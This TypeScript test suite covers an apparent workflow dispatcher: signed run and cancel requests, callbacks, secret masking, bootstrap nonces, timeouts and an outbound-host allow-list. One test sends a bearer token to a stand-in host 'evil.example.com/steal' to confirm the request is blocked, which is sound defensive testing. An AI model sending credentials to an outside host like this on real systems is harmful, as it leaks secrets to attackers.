import assert from "node:assert/strict";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import { register } from "node:module";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { before, describe, it } from "node:test";
import { pathToFileURL } from "node:url";

import type { StartResponse } from "../src/api.ts";
import { seal, sealKey, sign } from "../src/crypto.ts";

// Register a workerd shim for cloudflare:workers BEFORE dynamically importing
// ../src/index.ts so default.fetch(), startEvent(), execute(), callback(),
// Gate, Gs, BashRunner, and GsBridge execute directly from src/ without skipping router paths.
const CF_SHIM_HOOK = `
export async function resolve(specifier, context, nextResolve) {
  if (specifier === "cloudflare:workers") {
    return { url: "cf-dispatch-shim:workers", shortCircuit: true };
  }
  return nextResolve(specifier, context);
}
export async function load(url, context, nextLoad) {
  if (url === "cf-dispatch-shim:workers") {
    return {
      format: "module",
      shortCircuit: true,
      source: \`
        export class DurableObject {
          constructor(ctx, env) { this.ctx = ctx; this.env = env; }
          async alarm() {}
        }
        export class WorkerEntrypoint {
          constructor(ctx, env) { this.ctx = ctx; this.env = env; }
        }
        export class RpcTarget {}
      \`,
    };
  }
  return nextLoad(url, context);
}
`;

register("data:text/javascript," + encodeURIComponent(CF_SHIM_HOOK));

interface DispatchModule {
  Gate: new (ctx: unknown, env: unknown) => { fetch(req: Request): Promise<Response> };
  Gs: new (api: unknown, start: StartResponse, secretVariants?: readonly string[]) => unknown;
  BashRunner: new (ctx: unknown, env: unknown) => {
    startRun(runId: string): Promise<void>;
    consumeBootstrap(nonce: string): Promise<unknown>;
    finishAndDestroy(): Promise<void>;
    cancelRun(): Promise<void>;
    alarm(): Promise<void>;
  };
  GsBridge: new (ctx: unknown, env: unknown) => { fetch(req: Request): Promise<Response> };
  default: {
    fetch(request: Request, env: unknown, ctx: unknown): Promise<Response>;
  };
}

let dispatchMod: DispatchModule;

before(async () => {
  dispatchMod = (await import("../src/index.ts")) as unknown as DispatchModule;
});

const SECRET = "dispatch-runtime-test-secret";

function makeExecCtx(envRef: () => unknown) {
  const pending: Promise<unknown>[] = [];
  const ctx = {
    waitUntil(p: Promise<unknown>) {
      pending.push(p);
    },
    exports: {
      Gate: (opts: { props: unknown }) => new dispatchMod.Gate({ props: opts.props }, envRef()),
      GsBridge: (opts: { props: unknown }) => new dispatchMod.GsBridge({ props: opts.props }, envRef()),
    },
  };
  return {
    ctx,
    async drain() {
      while (pending.length > 0) {
        const batch = pending.splice(0);
        await Promise.all(batch);
      }
    },
  };
}

// Dynamic WorkerLoader shim that writes generated entrySource + user modules to
// a temp dir and executes the real entry module in Node 22.
function makeDynamicLoader() {
  const tempDirs: string[] = [];
  const loadedKeys: string[] = [];
  let seq = 0;

  const loader = {
    get(key: string, factory: () => Promise<{ mainModule: string; modules: Record<string, string>; globalOutbound?: unknown }>) {
      loadedKeys.push(key);
      return {
        getEntrypoint() {
          return {
            async run(kind: string, eventJson: string, gs: unknown, run: unknown, request?: unknown) {
              const cfg = await factory();
              const dir = mkdtempSync(join(tmpdir(), `wf-dyn-${++seq}-`));
              tempDirs.push(dir);
              for (const [modName, source] of Object.entries(cfg.modules)) {
                writeFileSync(join(dir, modName), source, "utf8");
              }
              const entryUrl = pathToFileURL(join(dir, cfg.mainModule)).href + `?v=${seq}`;
              const mod = await import(entryUrl);
              const entrypoint = new mod.default();
              return entrypoint.run(kind, eventJson, gs, run, request);
            },
          };
        },
      };
    },
  };

  return {
    loader,
    loadedKeys,
    cleanup() {
      for (const dir of tempDirs.splice(0)) {
        rmSync(dir, { recursive: true, force: true });
      }
    },
  };
}

function makeFakeBashRunnerNamespace(envRef: () => unknown) {
  const runners = new Map<
    string,
    {
      inst: InstanceType<DispatchModule["BashRunner"]>;
      alarmAtMs: number | null;
      startCalls: { image?: unknown; instance?: string; enableInternet?: boolean; env?: Record<string, string> }[];
      destroyCalls: number;
      interceptedHttp: { host: string; entrypoint: { fetch(req: Request): Promise<Response> } }[];
      interceptedHttps: { host: string; entrypoint: { fetch(req: Request): Promise<Response> } }[];
      waitUntils: Promise<unknown>[];
    }
  >();

  const ns = {
    idFromName(name: string) {
      return { name, toString: () => name };
    },
    recordFor(name: string) {
      let rec = runners.get(name);
      if (!rec) {
        const record = {
          inst: null as unknown as InstanceType<DispatchModule["BashRunner"]>,
          alarmAtMs: null as number | null,
          startCalls: [] as { image?: unknown; instance?: string; enableInternet?: boolean; env?: Record<string, string> }[],
          destroyCalls: 0,
          interceptedHttp: [] as { host: string; entrypoint: { fetch(req: Request): Promise<Response> } }[],
          interceptedHttps: [] as { host: string; entrypoint: { fetch(req: Request): Promise<Response> } }[],
          waitUntils: [] as Promise<unknown>[],
        };
        const doCtx = {
          storage: {
            setAlarm: async (ts: number) => {
              record.alarmAtMs = ts;
            },
            deleteAlarm: async () => {
              record.alarmAtMs = null;
            },
          },
          waitUntil: (p: Promise<unknown>) => {
            record.waitUntils.push(p);
          },
          exports: {
            Gate: (opts: { props: unknown }) => new dispatchMod.Gate({ props: opts.props }, envRef()),
            GsBridge: (opts: { props: unknown }) => new dispatchMod.GsBridge({ props: opts.props }, envRef()),
          },
          container: {
            running: false,
            images: { base: "img-base", node: "img-node", cloud: "img-cloud" },
            interceptOutboundHttp: async (host: string, entrypoint: { fetch(req: Request): Promise<Response> }) => {
              record.interceptedHttp.push({ host, entrypoint });
            },
            interceptOutboundHttps: async (host: string, entrypoint: { fetch(req: Request): Promise<Response> }) => {
              record.interceptedHttps.push({ host, entrypoint });
            },
            start: async (opts: { image?: unknown; instance?: string; enableInternet?: boolean; env?: Record<string, string> }) => {
              record.startCalls.push(opts);
            },
            setInactivityTimeout: async () => {},
            destroy: async () => {
              record.destroyCalls++;
            },
          },
        };
        record.inst = new dispatchMod.BashRunner(doCtx, envRef());
        runners.set(name, record);
        rec = record;
      }
      return rec;
    },
    get(id: { name: string }) {
      return ns.recordFor(id.name).inst;
    },
  };
  return ns;
}

async function signedDispatchRequest(path: "/run" | "/cancel", payload: Record<string, unknown>): Promise<Request> {
  const body = JSON.stringify(payload);
  const sig = await sign(SECRET, "dispatch", body);
  return new Request(`https://triggers.gitslice.io${path}`, {
    method: "POST",
    headers: {
      "content-type": "application/json",
      "x-gitslice-dispatch-signature": sig,
    },
    body,
  });
}

describe("workflow-dispatch default.fetch() router, startEvent(), execute(), and callback()", () => {
  it("handles GET /, 404, and enforces HMAC + ts window on /run and /cancel", async () => {
    const loaderHarness = makeDynamicLoader();
    const env: Record<string, unknown> = {
      LOADER: loaderHarness.loader,
      GITSLICE_API: "https://api.test",
      DISPATCH_SECRET: SECRET,
    };
    const bashNs = makeFakeBashRunnerNamespace(() => env);
    env.BASH_RUNNER = bashNs;
    const { ctx } = makeExecCtx(() => env);

    const root = await dispatchMod.default.fetch(new Request("https://triggers.gitslice.io/"), env, ctx);
    assert.equal(root.status, 200);
    assert.equal(await root.text(), "Gitslice workflow dispatcher\n");

    const notFound = await dispatchMod.default.fetch(new Request("https://triggers.gitslice.io/nope"), env, ctx);
    assert.equal(notFound.status, 404);

    // Bad/missing signature -> 401 on /run and /cancel.
    const badRunSig = await dispatchMod.default.fetch(
      new Request("https://triggers.gitslice.io/run", {
        method: "POST",
        headers: { "x-gitslice-dispatch-signature": "bad" },
        body: JSON.stringify({ run_id: "wrun_1", ts: Math.floor(Date.now() / 1000) }),
      }),
      env,
      ctx,
    );
    assert.equal(badRunSig.status, 401);

    const badCancelSig = await dispatchMod.default.fetch(
      new Request("https://triggers.gitslice.io/cancel", {
        method: "POST",
        body: JSON.stringify({ run_id: "wrun_1", ts: Math.floor(Date.now() / 1000) }),
      }),
      env,
      ctx,
    );
    assert.equal(badCancelSig.status, 401);

    // Bad JSON with valid signature -> 400.
    const rawBadJson = "{oops";
    const badJsonRun = await dispatchMod.default.fetch(
      new Request("https://triggers.gitslice.io/run", {
        method: "POST",
        headers: { "x-gitslice-dispatch-signature": await sign(SECRET, "dispatch", rawBadJson) },
        body: rawBadJson,
      }),
      env,
      ctx,
    );
    assert.equal(badJsonRun.status, 400);

    // Stale ts (>300s) and missing ts / run_id -> 400.
    const nowSec = Math.floor(Date.now() / 1000);
    for (const payload of [
      { run_id: "wrun_1", ts: nowSec - 305 },
      { run_id: "wrun_1", ts: nowSec + 305 },
      { run_id: "wrun_1" },
      { ts: nowSec },
    ]) {
      const rRun = await dispatchMod.default.fetch(await signedDispatchRequest("/run", payload), env, ctx);
      assert.equal(rRun.status, 400, JSON.stringify(payload));
      const rCancel = await dispatchMod.default.fetch(await signedDispatchRequest("/cancel", payload), env, ctx);
      assert.equal(rCancel.status, 400, JSON.stringify(payload));
    }

    loaderHarness.cleanup();
  });

  it("executes full POST /run -> StartRun -> entrySource (empty eventJson + callbackUrl + waitForCallback) -> FinishRun", async () => {
    const origFetch = globalThis.fetch;
    const loaderHarness = makeDynamicLoader();
    const rpcCalls: { path: string; body: Record<string, unknown> }[] = [];

    try {
      const env: Record<string, unknown> = {
        LOADER: loaderHarness.loader,
        GITSLICE_API: "https://api.test",
        DISPATCH_SECRET: SECRET,
      };
      env.BASH_RUNNER = makeFakeBashRunnerNamespace(() => env);
      const { ctx, drain } = makeExecCtx(() => env);

      globalThis.fetch = async (input, init) => {
        const url = new URL(String(input));
        const body = JSON.parse(String(init?.body ?? "{}")) as Record<string, unknown>;
        rpcCalls.push({ path: url.pathname, body });

        if (url.pathname.endsWith("/StartRun")) {
          const start: StartResponse = {
            run: { id: "wrun_evt1", account: "acme", workflowId: "ops/hook", folder: "/acme/ops", phase: "running" },
            eventJson: "", // empty EventJson must fall back cleanly to "{}" in entry.ts
            mainModule: "worker.mjs",
            modules: {
              "worker.mjs": `export default {
                async onEvent(event, gs) {
                  const baseCb = gs.callbackUrl();
                  const paramCb = gs.callbackUrl({ step: "deploy", attempt: 2 });
                  await gs.setOutput("event_keys", String(Object.keys(event).length));
                  await gs.setOutput("cb_base", baseCb);
                  await gs.setOutput("cb_param", paramCb);
                  gs.waitForCallback();
                },
              };`,
            },
            codeHash: "hash_evt1",
            secrets: { API_KEY: "super-secret-value" },
            network: ["api.example.com"],
            runToken: "gswr_tok_evt1",
            callbackUrl: "https://triggers.gitslice.io/cb/wrun_evt1/" + "a".repeat(64),
            deadlineUnixMs: Date.now() + 60_000,
          };
          return Response.json(start);
        }
        return Response.json({});
      };

      const res = await dispatchMod.default.fetch(
        await signedDispatchRequest("/run", { run_id: "wrun_evt1", ts: Math.floor(Date.now() / 1000) }),
        env,
        ctx,
      );
      assert.equal(res.status, 202);
      await drain();

      assert.equal(rpcCalls[0].path, "/gitslice.core.v1.WorkflowRunService/StartRun");
      assert.equal(rpcCalls[0].body.runId, "wrun_evt1");
      assert.equal(rpcCalls[0].body.dispatcherKey, SECRET);

      const outputs = rpcCalls
        .filter((c) => c.path.endsWith("/SetRunOutput"))
        .map((c) => [c.body.key, c.body.value]);
      assert.deepEqual(outputs, [
        ["event_keys", "0"],
        ["cb_base", "https://triggers.gitslice.io/cb/wrun_evt1/" + "a".repeat(64)],
        ["cb_param", `https://triggers.gitslice.io/cb/wrun_evt1/${"a".repeat(64)}?step=deploy&attempt=2`],
      ]);

      const finish = rpcCalls.find((c) => c.path.endsWith("/FinishRun"));
      assert.ok(finish);
      assert.equal(finish.body.conclusion, "success");
      assert.equal(finish.body.waitForCallback, true);
      assert.equal(finish.body.callback, undefined); // proto3 default false omitted in JSON
    } finally {
      globalThis.fetch = origFetch;
      loaderHarness.cleanup();
    }
  });

  it("handles POST /cb/<run>/<sig> for both wrun_ and run_, custom Response, HTTP callback forwarding, and error statuses", async () => {
    const origFetch = globalThis.fetch;
    const loaderHarness = makeDynamicLoader();
    const sig = "b".repeat(64);

    try {
      const env: Record<string, unknown> = {
        LOADER: loaderHarness.loader,
        GITSLICE_API: "https://api.test",
        DISPATCH_SECRET: SECRET,
      };
      env.BASH_RUNNER = makeFakeBashRunnerNamespace(() => env);
      const { ctx } = makeExecCtx(() => env);

      // Method / size validation.
      const badMethod = await dispatchMod.default.fetch(
        new Request(`https://triggers.gitslice.io/cb/wrun_1/${sig}`, { method: "GET" }),
        env,
        ctx,
      );
      assert.equal(badMethod.status, 405);

      const badLength = await dispatchMod.default.fetch(
        new Request(`https://triggers.gitslice.io/cb/wrun_1/${sig}`, {
          method: "POST",
          headers: { "content-length": String(2 * 1024 * 1024) },
          body: "small",
        }),
        env,
        ctx,
      );
      assert.equal(badLength.status, 413);

      // Non-matching run prefix or short signature -> 404.
      const badRoute = await dispatchMod.default.fetch(
        new Request(`https://triggers.gitslice.io/cb/other_1/${sig}`, { method: "POST", body: "{}" }),
        env,
        ctx,
      );
      assert.equal(badRoute.status, 404);

      const finishBodies: Record<string, unknown>[] = [];
      let forwarded: { url: string; body: string } | null = null;

      globalThis.fetch = async (input, init) => {
        const url = new URL(String(input));
        if (url.pathname.startsWith("/v1/runs/callback/")) {
          forwarded = { url: url.pathname, body: String(init?.body ?? "") };
          return new Response('{"forwarded":true}', {
            status: 202,
            headers: { "content-type": "application/json" },
          });
        }
        const body = JSON.parse(String(init?.body ?? "{}")) as Record<string, unknown>;
        if (url.pathname.endsWith("/StartCallback")) {
          const runId = String(body.runId);
          if (runId === "wrun_cb1") {
            return Response.json({
              run: { id: "wrun_cb1", account: "acme", workflowId: "ops/cb", folder: "/acme/ops", phase: "waiting" },
              eventJson: "",
              mainModule: "cb.mjs",
              modules: {
                "cb.mjs": `export default {
                  async onCallback(req, gs) {
                    const data = await req.json();
                    gs.finish();
                    return new Response("got:" + data.status, { status: 201 });
                  },
                };`,
              },
              codeHash: "hash_cb1",
              runToken: "gswr_cb1",
              deadlineUnixMs: Date.now() + 60_000,
            } satisfies StartResponse);
          }
          if (runId === "run_legacy2") {
            return Response.json({
              run: { id: "run_legacy2", account: "acme", workflowId: "ops/cb", folder: "/acme/ops", phase: "waiting" },
              eventJson: "{}",
              mainModule: "cb2.mjs",
              modules: {
                "cb2.mjs": `export default {
                  async onCallback(req, gs) {
                    gs.fail("failed with tok-secret-999");
                  },
                };`,
              },
              codeHash: "hash_cb2",
              secrets: { TOK: "tok-secret-999" },
              runToken: "gswr_cb2",
              deadlineUnixMs: Date.now() + 60_000,
            } satisfies StartResponse);
          }
          if (runId === "wrun_httpcb") {
            return new Response(
              JSON.stringify({ code: "failed_precondition", message: "workflow run has no worker or bash action" }),
              { status: 412, headers: { "content-type": "application/json" } },
            );
          }
          if (runId === "wrun_denied") {
            return new Response(JSON.stringify({ code: "permission_denied", message: "bad token" }), { status: 403 });
          }
          return new Response(JSON.stringify({ code: "not_found", message: "unknown run" }), { status: 404 });
        }
        if (url.pathname.endsWith("/FinishRun")) {
          finishBodies.push(body);
          return Response.json({});
        }
        return Response.json({});
      };

      // 1. wrun_ prefix with custom Response.
      const cb1 = await dispatchMod.default.fetch(
        new Request(`https://triggers.gitslice.io/cb/wrun_cb1/${sig}`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ status: "green" }),
        }),
        env,
        ctx,
      );
      assert.equal(cb1.status, 201);
      assert.equal(await cb1.text(), "got:green");
      assert.equal(finishBodies[0].conclusion, "success");
      assert.equal(finishBodies[0].callback, true);

      // 2. run_ prefix returning null -> default {"ok":true}, gs.fail masks secret.
      const cb2 = await dispatchMod.default.fetch(
        new Request(`https://triggers.gitslice.io/cb/run_legacy2/${sig}`, {
          method: "POST",
          body: "{}",
        }),
        env,
        ctx,
      );
      assert.equal(cb2.status, 200);
      assert.deepEqual(await cb2.json(), { ok: true });
      assert.equal(finishBodies[1].conclusion, "failure");
      assert.equal(finishBodies[1].error, "failed with ***");

      // 3. HTTP action callback forwarding fallback.
      const cbHttp = await dispatchMod.default.fetch(
        new Request(`https://triggers.gitslice.io/cb/wrun_httpcb/${sig}`, {
          method: "POST",
          body: '{"step":"done"}',
        }),
        env,
        ctx,
      );
      assert.equal(cbHttp.status, 202);
      assert.equal(await cbHttp.text(), '{"forwarded":true}');
      assert.deepEqual(forwarded, { url: `/v1/runs/callback/wrun_httpcb/${sig}`, body: '{"step":"done"}' });

      // 4. Error status mapping (403 and 404).
      const cbDenied = await dispatchMod.default.fetch(
        new Request(`https://triggers.gitslice.io/cb/wrun_denied/${sig}`, { method: "POST", body: "{}" }),
        env,
        ctx,
      );
      assert.equal(cbDenied.status, 403);

      const cbNotFound = await dispatchMod.default.fetch(
        new Request(`https://triggers.gitslice.io/cb/wrun_missing/${sig}`, { method: "POST", body: "{}" }),
        env,
        ctx,
      );
      assert.equal(cbNotFound.status, 404);
    } finally {
      globalThis.fetch = origFetch;
      loaderHarness.cleanup();
    }
  });

  it("Gate.fetch() opens placeholders for allowed hosts and blocks disallowed hosts with 403", async () => {
    const origFetch = globalThis.fetch;
    try {
      const key = await sealKey(SECRET);
      const scope = "acme:/acme/ops:hash1";
      const placeholder = await seal(key, { v: "real-api-secret", code: scope, exp: Date.now() + 60_000 });
      let seenAuth = "";

      globalThis.fetch = async (_input, init) => {
        seenAuth = new Headers(init?.headers).get("authorization") ?? "";
        return new Response("upstream-ok", { status: 200 });
      };

      const gate = new dispatchMod.Gate(
        { props: { network: ["api.github.com"], scope, secretValues: ["real-api-secret"] } },
        { DISPATCH_SECRET: SECRET },
      );

      const okRes = await gate.fetch(
        new Request("https://api.github.com/repos", {
          headers: { authorization: `Bearer ${placeholder}` },
        }),
      );
      assert.equal(okRes.status, 200);
      assert.equal(seenAuth, "Bearer real-api-secret");

      const blockedRes = await gate.fetch(
        new Request("https://evil.example.com/steal", {
          headers: { authorization: `Bearer ${placeholder}` },
        }),
      );
      assert.equal(blockedRes.status, 403);
      assert.doesNotMatch(await blockedRes.text(), /real-api-secret/);
    } finally {
      globalThis.fetch = origFetch;
    }
  });
});

describe("BashRunner DO alarm watchdog, consumeBootstrap, cancel, and GsBridge.fetch()", () => {
  it("runs POST /run (action=bash) -> GsBridge /bootstrap + /archive + /logs + /finish -> teardown", async () => {
    const origFetch = globalThis.fetch;
    const rpcCalls: { path: string; body: Record<string, unknown> }[] = [];

    try {
      const env: Record<string, unknown> = {
        GITSLICE_API: "https://api.test",
        DISPATCH_SECRET: SECRET,
      };
      const bashNs = makeFakeBashRunnerNamespace(() => env);
      env.BASH_RUNNER = bashNs;
      const { ctx, drain } = makeExecCtx(() => env);

      globalThis.fetch = async (input, init) => {
        const url = new URL(String(input));
        if (url.pathname === "/v1/runs/archive") {
          assert.equal(new Headers(init?.headers).get("authorization"), "Bearer gswr_bash_1");
          return new Response("tar-gz-bytes", { status: 200, headers: { "content-type": "application/gzip" } });
        }
        const body = JSON.parse(String(init?.body ?? "{}")) as Record<string, unknown>;
        rpcCalls.push({ path: url.pathname, body });
        if (url.pathname.endsWith("/StartRun")) {
          return Response.json({
            run: { id: "wrun_bash1", account: "acme", workflowId: "ops/build", folder: "/acme/ops", phase: "running" },
            action: "bash",
            eventJson: '{"ref":"main"}',
            modules: {},
            mainModule: "",
            codeHash: "hash_bash1",
            secrets: { DEPLOY_KEY: "super-secret-deploy-key" },
            reveal: ["DEPLOY_KEY"],
            network: ["api.cloudflare.com"],
            egress: "http-gate",
            runToken: "gswr_bash_1",
            deadlineUnixMs: Date.now() + 300_000,
            bashScript: "echo hello",
            bashRuntime: "node",
            bashSize: "basic",
            bashCheckout: "folder",
            timeoutMs: 120_000,
          } satisfies StartResponse);
        }
        return Response.json({});
      };

      // Dispatch bash run through default.fetch().
      const runRes = await dispatchMod.default.fetch(
        await signedDispatchRequest("/run", { run_id: "wrun_bash1", action: "bash", ts: Math.floor(Date.now() / 1000) }),
        env,
        ctx,
      );
      assert.equal(runRes.status, 202);
      await drain();

      const rec = bashNs.recordFor("wrun_bash1");
      assert.equal(rec.startCalls.length, 1);
      assert.equal(rec.startCalls[0].image, "img-node");
      assert.equal(rec.startCalls[0].enableInternet, false);
      const nonce = rec.startCalls[0].env?.BOOTSTRAP_NONCE ?? "";
      assert.equal(nonce.length, 64);
      assert.ok(rec.alarmAtMs !== null);
      assert.equal(rec.interceptedHttp.length, 1);
      assert.equal(rec.interceptedHttp[0].host, "gitslice.internal");
      assert.equal(rec.interceptedHttps.length, 1);
      assert.equal(rec.interceptedHttps[0].host, "*");

      const bridge = rec.interceptedHttp[0].entrypoint;

      // Wrong nonce rejected via GsBridge -> BashRunner.consumeBootstrap.
      const badBoot = await bridge.fetch(
        new Request("http://gitslice.internal/bootstrap", { headers: { "x-bootstrap-nonce": "wrong-nonce" } }),
      );
      assert.equal(badBoot.status, 403);

      // Valid nonce returns bootstrap payload once and burns nonce atomically.
      const okBoot = await bridge.fetch(
        new Request("http://gitslice.internal/bootstrap", { headers: { "x-bootstrap-nonce": nonce } }),
      );
      assert.equal(okBoot.status, 200);
      const payload = (await okBoot.json()) as { script: string; env: Record<string, string> };
      assert.equal(payload.script, "echo hello");
      assert.equal(payload.env.DEPLOY_KEY, "super-secret-deploy-key");

      // Replay fails with 403 and direct consumeBootstrap returns null.
      const replayBoot = await bridge.fetch(
        new Request("http://gitslice.internal/bootstrap", { headers: { "x-bootstrap-nonce": nonce } }),
      );
      assert.equal(replayBoot.status, 403);
      assert.equal(await rec.inst.consumeBootstrap(nonce), null);

      // GsBridge /archive proxies archive stream.
      const archiveRes = await bridge.fetch(new Request("http://gitslice.internal/archive"));
      assert.equal(archiveRes.status, 200);
      assert.equal(await archiveRes.text(), "tar-gz-bytes");

      // GsBridge /logs masks secrets before calling AppendRunLog.
      const logRes = await bridge.fetch(
        new Request("http://gitslice.internal/logs", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ lines: [{ stream: "stdout", text: "key=super-secret-deploy-key" }] }),
        }),
      );
      assert.equal(logRes.status, 200);
      const logCall = rpcCalls.find((c) => c.path.endsWith("/AppendRunLog"));
      assert.deepEqual(logCall?.body.lines, [{ stream: "stdout", text: "key=***" }]);

      // GsBridge /finish calls FinishRun and destroys container + deletes alarm.
      const finRes = await bridge.fetch(
        new Request("http://gitslice.internal/finish", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ conclusion: "success", exit_code: 0 }),
        }),
      );
      assert.equal(finRes.status, 200);
      assert.equal(rec.destroyCalls, 1);
      assert.equal(rec.alarmAtMs, null);
    } finally {
      globalThis.fetch = origFetch;
    }
  });

  it("BashRunner.alarm() settles stuck run with timed_out and POST /cancel tears down container", async () => {
    const origFetch = globalThis.fetch;
    const finishCalls: Record<string, unknown>[] = [];

    try {
      const env: Record<string, unknown> = {
        GITSLICE_API: "https://api.test",
        DISPATCH_SECRET: SECRET,
      };
      const bashNs = makeFakeBashRunnerNamespace(() => env);
      env.BASH_RUNNER = bashNs;
      const { ctx, drain } = makeExecCtx(() => env);

      globalThis.fetch = async (input, init) => {
        const url = new URL(String(input));
        const body = JSON.parse(String(init?.body ?? "{}")) as Record<string, unknown>;
        if (url.pathname.endsWith("/StartRun")) {
          const runId = String(body.runId);
          return Response.json({
            run: { id: runId, account: "acme", workflowId: "ops/hang", folder: "/acme/ops", phase: "running" },
            action: "bash",
            eventJson: "{}",
            modules: {},
            mainModule: "",
            codeHash: "hash_hang",
            runToken: `gswr_${runId}`,
            deadlineUnixMs: Date.now() + 60_000,
            bashScript: "sleep 9999",
            timeoutMs: 30_000,
          } satisfies StartResponse);
        }
        if (url.pathname.endsWith("/FinishRun")) {
          finishCalls.push(body);
        }
        return Response.json({});
      };

      // 1. Start bash run and trigger BashRunner.alarm() watchdog timeout.
      await dispatchMod.default.fetch(
        await signedDispatchRequest("/run", { run_id: "wrun_timeout1", action: "bash", ts: Math.floor(Date.now() / 1000) }),
        env,
        ctx,
      );
      await drain();
      const timeoutRec = bashNs.recordFor("wrun_timeout1");
      assert.ok(timeoutRec.alarmAtMs !== null);

      await timeoutRec.inst.alarm();
      assert.equal(finishCalls.length, 1);
      assert.equal(finishCalls[0].runToken, "gswr_wrun_timeout1");
      assert.equal(finishCalls[0].conclusion, "timed_out");
      assert.match(String(finishCalls[0].error), /watchdog timeout/);
      assert.equal(timeoutRec.destroyCalls, 1);
      assert.equal(timeoutRec.alarmAtMs, null);

      // Firing alarm() again after completion does not call FinishRun twice.
      await timeoutRec.inst.alarm();
      assert.equal(finishCalls.length, 1);
      assert.equal(timeoutRec.destroyCalls, 2);

      // 2. Start another bash run and cancel it through POST /cancel.
      await dispatchMod.default.fetch(
        await signedDispatchRequest("/run", { run_id: "wrun_cancel1", action: "bash", ts: Math.floor(Date.now() / 1000) }),
        env,
        ctx,
      );
      await drain();
      const cancelRec = bashNs.recordFor("wrun_cancel1");
      assert.ok(cancelRec.alarmAtMs !== null);

      const cancelRes = await dispatchMod.default.fetch(
        await signedDispatchRequest("/cancel", { run_id: "wrun_cancel1", ts: Math.floor(Date.now() / 1000) }),
        env,
        ctx,
      );
      assert.equal(cancelRes.status, 202);
      await drain();
      assert.equal(cancelRec.destroyCalls, 1);
      assert.equal(cancelRec.alarmAtMs, null);
    } finally {
      globalThis.fetch = origFetch;
    }
  });
});

describe("workflow-dispatch post-deploy smoke HTTP contract", () => {
  it("satisfies GET / (200) and unauthenticated POST /run (401) over loopback HTTP", async () => {
    const loaderHarness = makeDynamicLoader();
    const env: Record<string, unknown> = {
      LOADER: loaderHarness.loader,
      GITSLICE_API: "https://api.test",
      DISPATCH_SECRET: SECRET,
    };
    env.BASH_RUNNER = makeFakeBashRunnerNamespace(() => env);

    const server = http.createServer(async (req, res) => {
      const chunks: Buffer[] = [];
      for await (const c of req) chunks.push(Buffer.from(c));
      const body = chunks.length > 0 ? Buffer.concat(chunks) : undefined;
      const webReq = new Request(`http://127.0.0.1${req.url ?? "/"}`, {
        method: req.method,
        headers: req.headers as Record<string, string>,
        body: req.method === "GET" || req.method === "HEAD" ? undefined : body,
      });
      const { ctx } = makeExecCtx(() => env);
      const webRes = await dispatchMod.default.fetch(webReq, env, ctx);
      res.statusCode = webRes.status;
      webRes.headers.forEach((v, k) => res.setHeader(k, v));
      res.end(Buffer.from(await webRes.arrayBuffer()));
    });

    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    const addr = server.address();
    assert.ok(addr && typeof addr === "object");
    const baseUrl = `http://127.0.0.1:${addr.port}`;

    try {
      const rootRes = await fetch(`${baseUrl}/`);
      assert.equal(rootRes.status, 200);
      assert.match(await rootRes.text(), /Gitslice workflow dispatcher/);

      const runRes = await fetch(`${baseUrl}/run`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: "{}",
      });
      assert.equal(runRes.status, 401);
    } finally {
      server.close();
      loaderHarness.cleanup();
    }
  });
});
